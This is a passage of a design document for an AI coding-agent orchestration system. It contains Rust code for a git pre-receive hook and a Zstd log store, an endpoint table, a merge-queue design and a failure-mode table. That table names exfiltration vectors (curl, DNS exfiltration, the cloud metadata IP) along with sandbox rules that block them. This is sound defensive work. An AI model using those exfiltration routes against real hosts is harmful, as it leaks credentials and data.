        ifr.ifr_name[0] = b'l' as libc::c_char;
        ifr.ifr_name[1] = b'o' as libc::c_char;
        if libc::ioctl(fd, libc::SIOCGIFFLAGS as _, &mut ifr) < 0 {
            libc::close(fd);
            return Err(std::io::Error::last_os_error());
        }
        ifr.ifr_ifru.ifru_flags |= (libc::IFF_UP | libc::IFF_RUNNING) as i16;
        let rc = libc::ioctl(fd, libc::SIOCSIFFLAGS as _, &ifr);
        libc::close(fd);
        if rc < 0 { return Err(std::io::Error::last_os_error()); }
        Ok(())
    }
}
```

```rust
//! crates/sig-git-hook/src/main.rs (Installed as `<bare_repo>/hooks/pre-receive`)
//! Enforces strict per-run ref isolation and blocks direct pushes to protected branches.

use std::io::{self, BufRead};

fn main() {
    let principal = std::env::var("SIG_PUSH_PRINCIPAL").unwrap_or_default();
    let default_branch = std::env::var("SIG_DEFAULT_BRANCH").unwrap_or_else(|_| "main".into());
    let protected_ref = format!("refs/heads/{default_branch}");

    for line in io::stdin().lock().lines() {
        let line = line.expect("stdin");
        let mut parts = line.split_whitespace();
        let (_old_oid, _new_oid, refname) = match (parts.next(), parts.next(), parts.next()) {
            (Some(o), Some(n), Some(r)) => (o, n, r),
            _ => deny("malformed pre-receive line"),
        };

        if let Some(run_id) = principal.strip_prefix("run:") {
            let allowed_head = format!("refs/sig/runs/{run_id}/head");
            let allowed_dirty = format!("refs/sig/runs/{run_id}/dirty");
            if refname != allowed_head && refname != allowed_dirty {
                deny(&format!("run {run_id} may only push {allowed_head} or {allowed_dirty}, got {refname}"));
            }
        } else if principal == "landd" {
            if refname != protected_ref && !refname.starts_with("refs/sig/land/") {
                deny(&format!("landd cannot update {refname}"));
            }
        } else if principal.starts_with("owner_override:") {
            // Audited in SQL before spawning git-receive-pack; permitted.
        } else {
            deny("unauthenticated git push principal");
        }
    }
}

fn deny(reason: &str) -> ! {
    eprintln!("sig-git-hook refused push: {reason}");
    std::process::exit(1);
}
```

---

### 2.5 Complete `sigd` HTTP, WebSocket & Runner Wire Surface (`12` Endpoints Total)

| Endpoint | Transport | Caller | Purpose & Payload Contract |
| :--- | :--- | :--- | :--- |
| `GET /v1/ws?workspace_id=&since_seq=` | `WSS` | `/app` UI, `sig` CLI | Subscribes to gap-free `updated_seq` SQL row deltas (`task`, `run`, `approval`, `land`) + ephemeral room presence. |
| `GET /v1/runs/:id/stream?from_seq=` | `HTTPS` / `SSE` | `/app` UI, `sig logs` | Streams historical `.zst` chunks via `pread` binary search on `.idx`, then attaches to `ActiveStreamWriter::live_tx`. |
| `POST /v1/tasks` & `PATCH /v1/tasks/:id` | `HTTPS` | `/app` UI, `sig` CLI | Create task, update status, or acquire/release `lease_fence`. |
| `POST /v1/runs` | `HTTPS` | `/app` UI, `sig` CLI | Reserves `budget_micro_usd` on `spend_grants` (`reserved + settled <= ceiling`), pins `base_sha`, inserts `runs(status='queued')`. |
| `POST /v1/runs/:id/cancel` | `HTTPS` | `/app` UI, `sig` CLI | Pushes immediate `KillRun` over `/v1/runner-ws` (`cgroup.kill` + `keygate` `revoke` in `<50 ms`) and captures `dirty_sha`. |
| `POST /v1/runs/attach` | `HTTPS` | `sig attach` | Registers BYO local harness session, bumps `tasks.lease_fence`, issues short-lived runner session token. |
| `GET /v1/runner-ws` | `WSS` / `UDS` | `sig-runnerd`, `sig attach` | Multiplexed binary/NDJSON stream: `LeaseNextRun`, `Heartbeat { attempt_fence, spent_micro_usd }`, `AppendLogBatch`, `CompleteRun`, `KillRun`. |
| `POST /v1/approvals` & `POST /v1/approvals/:id/decide` | `HTTPS` | Runner MCP / Human | Runner parks on external write (`request_blake3`); human owner/member approves/rejects; `sigd` executes 1-shot `keygate` call with `Idempotency-Key`. |
| `GET /v1/repos/:id/diff?base=&head=` | `HTTPS` | `/app` UI | Streams `git diff-tree -p -M` directly from bare repo (`Cache-Control: immutable`). |
| `POST /v1/land` | `HTTPS` | `/app` UI, `sig submit` | Enqueues `candidate_sha` onto `land_queue` and wakes repo's `landd` task. |
| `/git/:ws/:repo.git/*` | Smart Git HTTP | Runners, `sig submit` | `git-upload-pack` & `git-receive-pack` guarded by `MacaroonV1` / user auth + `sig-git-hook`. |

---

## 3. High-Throughput Swarm Log Streaming, Diffs, and `landd` Merge Queue

### 3.1 Seekable Zstd `StreamStore` (`0` SQL Writes per Token, `O(1)` Tail & Seek)

`sigd` stores all run transcripts and test logs on disk in **append-only Zstd-Seekable files** paired with a **24-byte fixed-stride binary index**—handling `50,000+` log events/sec on a single node without touching SQLite or Postgres:

```text
<run_id>.zst : [Zstd Frame 0 (~9 KiB)] [Zstd Frame 1 (~11 KiB)] ... [Zstd Frame M]
<run_id>.idx : [IdxEntry 0 (24 B)]     [IdxEntry 1 (24 B)]      ... [IdxEntry M (24 B)]

#[repr(C)] // Big-endian on disk, 24 bytes exact:
struct IdxEntry {
    first_seq:  u64, // Monotonic event sequence number of first NDJSON line in frame
    zst_offset: u64, // Byte offset in <run_id>.zst
    zst_len:    u32, // Compressed byte length of this Zstd frame
    raw_len:    u32, // Uncompressed byte length (capped at ~65,536 B)
}
```

```rust
//! crates/sigd/src/stream_store.rs
use bytes::{Bytes, BytesMut};
use std::fs::{File, OpenOptions};
use std::io::{self, Seek, SeekFrom, Write};
use std::os::unix::fs::FileExt; // pread() for lock-free concurrent HTTP range reads!
use std::path::Path;
use tokio::sync::broadcast;

const FLUSH_RAW_THRESHOLD: usize = 64 * 1024; // 64 KiB per independent seekable Zstd frame
const IDX_STRIDE: u64 = 24;

pub struct ActiveStreamWriter {
    zst_file: File,
    idx_file: File,
    zst_pos: u64,
    next_seq: u64,
    frame_first_seq: u64,
    unflushed_raw: BytesMut,
    pub live_tx: broadcast::Sender<Bytes>, // Zero-copy fanout to all watching WebSocket clients
}

impl ActiveStreamWriter {
    pub fn open(zst_path: &Path, idx_path: &Path) -> io::Result<Self> {
        let mut zst_file = OpenOptions::new().create(true).read(true).append(true).open(zst_path)?;
        let mut idx_file = OpenOptions::new().create(true).read(true).append(true).open(idx_path)?;
        let zst_pos = zst_file.seek(SeekFrom::End(0))?;
        let idx_len = idx_file.seek(SeekFrom::End(0))?;
        // Crash recovery: truncate any torn < 24B trailing index entry and recover exact next_seq in O(1)!
        let valid_idx_len = idx_len - (idx_len % IDX_STRIDE);
        if valid_idx_len != idx_len {
            idx_file.set_len(valid_idx_len)?;
        }
        let next_seq = if valid_idx_len == 0 {
            1
        } else {
            let mut last = [0u8; 24];
            idx_file.read_exact_at(&mut last, valid_idx_len - IDX_STRIDE)?;
            let z_off = u64::from_be_bytes(last[8..16].try_into().unwrap());
            let z_len = u32::from_be_bytes(last[16..20].try_into().unwrap()) as usize;
            let mut compressed = vec![0u8; z_len];
            zst_file.read_exact_at(&mut compressed, z_off)?;
            let raw = zstd::bulk::decompress(&compressed, 256 * 1024)
                .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))?;
            let lines_in_last = bytecount_newlines(&raw) as u64;
            u64::from_be_bytes(last[0..8].try_into().unwrap()) + lines_in_last
        };
        let (live_tx, _) = broadcast::channel(2048);
        Ok(Self {
            zst_file,
            idx_file,
            zst_pos,
            next_seq,
            frame_first_seq: next_seq,
            unflushed_raw: BytesMut::with_capacity(FLUSH_RAW_THRESHOLD + 8192),
            live_tx,
        })
    }

    /// Append pre-formatted NDJSON event lines, broadcast immediately in <1ms,
    /// and flush an independent 64 KiB Zstd frame whenever threshold is crossed.
    pub fn append_events(&mut self, ndjson_batch: &[u8], event_count: u64) -> io::Result<u64> {
        if event_count == 0 { return Ok(self.next_seq); }
        if self.unflushed_raw.is_empty() {
            self.frame_first_seq = self.next_seq;
        }
        self.unflushed_raw.extend_from_slice(ndjson_batch);
        self.next_seq += event_count;
        let _ = self.live_tx.send(Bytes::copy_from_slice(ndjson_batch));
        if self.unflushed_raw.len() >= FLUSH_RAW_THRESHOLD {
            self.flush_frame()?;
        }
        Ok(self.next_seq)
    }

    pub fn flush_frame(&mut self) -> io::Result<()> {
        if self.unflushed_raw.is_empty() { return Ok(()); }
        let raw = self.unflushed_raw.split();
        let compressed = zstd::bulk::compress(&raw, 3)
            .map_err(|e| io::Error::other(format!("zstd: {e}")))?;
        self.zst_file.write_all(&compressed)?;
        let mut entry = [0u8; 24];
        entry[0..8].copy_from_slice(&self.frame_first_seq.to_be_bytes());
        entry[8..16].copy_from_slice(&self.zst_pos.to_be_bytes());
        entry[16..20].copy_from_slice(&(compressed.len() as u32).to_be_bytes());
        entry[20..24].copy_from_slice(&(raw.len() as u32).to_be_bytes());
        self.idx_file.write_all(&entry)?;
        self.zst_pos += compressed.len() as u64;
        self.frame_first_seq = self.next_seq;
        Ok(())
    }
}

/// Lock-free random-access reader using `pread`: binary-searches `.idx` in <=14 steps!
pub fn read_stream_range(zst_file: &File, idx_bytes: &[u8], target_seq: u64) -> io::Result<Vec<u8>> {
    let count = idx_bytes.len() / 24;
    if count == 0 { return Ok(Vec::new()); }
    let mut lo = 0usize;
    let mut hi = count;
    while lo + 1 < hi {
        let mid = lo + (hi - lo) / 2;
        let first_seq = u64::from_be_bytes(idx_bytes[mid * 24..mid * 24 + 8].try_into().unwrap());
        if first_seq <= target_seq { lo = mid; } else { hi = mid; }
    }
    let rec = &idx_bytes[lo * 24..(lo + 1) * 24];
    let z_off = u64::from_be_bytes(rec[8..16].try_into().unwrap());
    let z_len = u32::from_be_bytes(rec[16..20].try_into().unwrap()) as usize;
    let r_len = u32::from_be_bytes(rec[20..24].try_into().unwrap()) as usize;
    let mut buf = vec![0u8; z_len];
    zst_file.read_exact_at(&mut buf, z_off)?;
    zstd::bulk::decompress(&buf, r_len).map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))
}

fn bytecount_newlines(b: &[u8]) -> usize { b.iter().filter(|&&c| c == b'\n').count() }
```

#### Browser Rendering Rules (Zero-Jank Guarantee on `100,000`-Line Logs)
1. **Large Tool Output Sidecars:** Any single `tool_out` payload `> 4 KiB` is written in full to `<run_id>.zst` at a recorded `(seq, byte_len)`, while the live WebSocket broadcast carries a truncated `1 KiB` head/tail preview + `"truncated_bytes": N`. Expanding it in `/app` calls `GET /v1/runs/:id/stream?seq=<seq>`.
2. **`requestAnimationFrame` Batching + Virtualization:** WebSocket `onmessage` pushes decoded events into a non-reactive ring buffer; a single `requestAnimationFrame` callback drains once per `16.6 ms` into `@tanstack/react-virtual`. Completed message blocks memoize permanently (`React.memo` by `seq`); *only* the active streaming tail line runs incremental markdown parsing.

---

### 3.2 `landd` Speculative Batch Merge Queue & Real Test Execution

Instead of `SIG v1`'s `65-minute` Windows `land-auto.mjs` lock, every repo runs a lightweight single-owner `landd` loop directly against `<repo_id>.git`:

```mermaid
flowchart TD
  Q["Dequeue up to K=4 queued items\n[C_1, C_2, C_3, C_4]\nexpected_old = refs/heads/main"] --> M["In-Memory git merge-tree --write-tree\nCompose M_1 -> M_2 -> M_3 -> M_4\n(<15ms against bare repo, 0 worktrees)"]
  M -->|"C_i conflicts"| Drop["Mark C_i = 'conflicted' (with file list)\nContinue composing remaining peers!"]
  M -->|"Composed tip M_top"| Test["Materialize M_top into bwrap overlay\n(Read-only warm cache lowerdir + tmpfs upperdir)\nRun real repos.test_cmd (affected cones)"]
  Test -->|"EXIT 0 (or no redder than expected_old)"| Push["Persist Delivery record ->\nAtomic git update-ref / --force-with-lease CAS\nRead destination ancestry -> Mark 'landed'"]
  Test -->|"New test failure"| Bisect["Binary bisect M_1..M_k (<= 2 extra runs)\nMark culprit C_bad = 'test_failed'\nLand clean survivors automatically"]
```

#### Concrete `landd` Execution & Recovery Rules
1. **Fix the 3-Line `flock` Drop Ordering first:** Patch `landd`'s lock guard so file synchronization completes *before* file descriptor close/drop releases `flock` (`HARDENING.md`).
2. **Fast-Path Disjoint Cone Cache (`ast-sweep`):** Before spawning `bwrap`, `landd` hashes `(unit_id, cone_blob_oids, test_cmd, runtime_id)`. Pure docs edits or changes disjoint from unaffected packages skip redundant test suites in `<10 ms`; any dynamic/unresolvable import widens conservatively to the full `repos.test_cmd` (`cone_model = "strict"`).
3. **Real Tests Only:** `landd` executes the repository's real build, unit, integration, and headless Playwright binaries inside `bwrap`. There are **zero** LLM "judge" gates in the merge path and **zero** `.decl.json` file-lock manifests.
4. **Destination Dominance on Crash / Timeout (`landd` SPEC §1.2–1.3):** Before pushing to GitHub (when `github_full_name` is configured), `landd` fsyncs a `Delivery` record `{ repo_id, target_branch, expected_old, merged_sha }`. If `git push --force-with-lease` times out or `landd` restarts mid-flight, recovery runs `git ls-remote` + ancestry check against the push destination *before* retrying or declining—eliminating duplicate merges and lost lands.

---

## 4. Concrete Failure Modes, Edge Cases & Mitigations

| Failure Scenario | What Happened in `SIG v1` | Exact `SIG v2` Kernel / Protocol Handling |
| :--- | :--- | :--- |
| **`sig-runnerd` crashes or gets `SIGKILL`ed mid-run** | Child `claude`/`node` stayed alive `6.69s+` making unbilled frontier LLM calls and corrupting shared checkout. | Kernel fires `SIGKILL` via `PR_SET_PDEATHSIG` within `<5 ms`. On restart, `sig-runnerd` sweeps any leftover `/sys/fs/cgroup/sig-runs.slice/run-*.scope` via `cgroup.kill`, snapshots `<worktree>` to `refs/sig/runs/<id>/dirty`, and `keygate` expires the run's `MacaroonV1` deadline. |
| **Agent spawns a background daemon or fork-bomb in tests** | Escaped process group, hung runner pipeline indefinitely, exhausted host PIDs/RAM. | `pids.max = 512` + `memory.max` + `memory.swap.max = 0` inside `run-<id>.scope`. Teardown writes `"1\n"` to `cgroup.kill`, atomically killing every process in the cgroup regardless of `setsid()`/double-forking. |
| **Prompt injection tries `curl` / DNS exfil / AWS IMDS `169.254.169.254`** | Succeeded with full host network + ambient env vars. | `bwrap --unshare-net` has **zero external NIC and zero DNS**. Only `127.0.0.1:4100` (`keygate` UDS) exists. Even in `allowlist_proxy` mode, host-side dialer blocks all RFC1918/link-local/IMDS IPs after DNS resolution (defeating DNS rebinding). |
| **Upstream LLM echoes API key in debug error or stream** | Logged straight into Postgres & browser transcripts. | `keygate` `EchoGuard` holds back a 15-byte suffix window across SSE chunks and aborts + withholds the stream before forwarding any 16-byte run of active or retired secrets (`SPEC.md` §1.3). |
| **Network drops mid-POST to Stripe / GitHub / LLM** | Auto-retried blindly (double side-effect) or stuck forever in `44` `reconciliation_required` rows. | `keygate` marks in-flight interrupted tickets `Uncertain` in `journal.wal` and refuses blind resend until token expiry/reconciliation; approved external writes carry deterministic `Idempotency-Key = approval.id`. |
| **Stale/zombie runner reports completion after lease timeout** | Overwrote newer attempt's task status (`POD-01` wipeout). | Every `runs` claim increments `attempt_fence`; `sigd` rejects `Heartbeat` / `Complete` RPCs where `req.attempt_fence != runs.attempt_fence`, while still preserving any pushed `refs/sig/runs/<id>/dirty` tree for human inspection. |
| **Power loss or disk-full during log/journal write** | Corrupted JSONL state files or silently dropped billing records. | `keygate` `ftruncate`s short writes and fails closed (`poisoned`) if rollback/`fdatasync` fails (`SPEC.md` §1.4). `StreamStore` truncates `<24 B` torn `.idx` tails on open and recovers `next_seq` from the last complete Zstd frame. |
| **Two PRs/runs queue simultaneously, one has a broken test** | Serial `65m` queue blocked everyone behind one red run. | `landd` composes `[C_1..C_4]` in `<15 ms` via `git merge-tree --write-tree`, bisects on failure, fails only `C_bad`, and fast-forwards the clean siblings in one `--force-with-lease` CAS push. |

---

## 5. Crisp Build & Cutover Sequence (No Big-Bang Freeze)

1. **Week 1 — `sigd` Core + Bare Git + `StreamStore` (`~6k LOC` new glue):**
   - Stand up `crates/sigd` with the 9-table SQLite/PG16 schema, `/v1/ws` `updated_seq` delta hub, Smart Git HTTP + `sig-git-hook` over `/var/lib/sigd/repos`, and `StreamStore` `.zst`/`.idx` log streaming.
   - Wire existing `/app` TanStack Router UI (`Tasks`, `Runs`, `Diffs`, `ApprovalsInbox`) to `/v1/*` + `/v1/ws`, deleting the `16` Supabase `postgres_changes` listeners and `Y.Doc` `pg_toast` writers.
2. **Week 2 — `sig-runnerd` + `keygate` UDS Sandbox + `sig attach`:**
   - Wire `spawn_bwrap_sandbox` (`cgroup.kill` + `PR_SET_PDEATHSIG` + `--unshare-net` UDS relay) to `~/dev/keygate` (`uid = keygate`) across `persvati` and the 4 Linux SIG mesh boxes (`claude`, `codex`, `agy` harnesses).
   - Ship `sig attach` + `sig submit` (`<=10` MCP tools) so Ember & Alif's interactive laptop sessions stream into the exact same `/app` room.
3. **Week 3 — `landd` Merge Queue + Cutover:**
   - Apply the 3-line `flock` Drop fix in `~/dev/landd`, wire `landd` to `land_queue` + bare repo `refs/heads/<default_branch>`, and retire `land-auto.mjs`, `HOT-WRITER.lock`, `.decl.json` locks, and Hatchet (`scale 1 -> 0`).
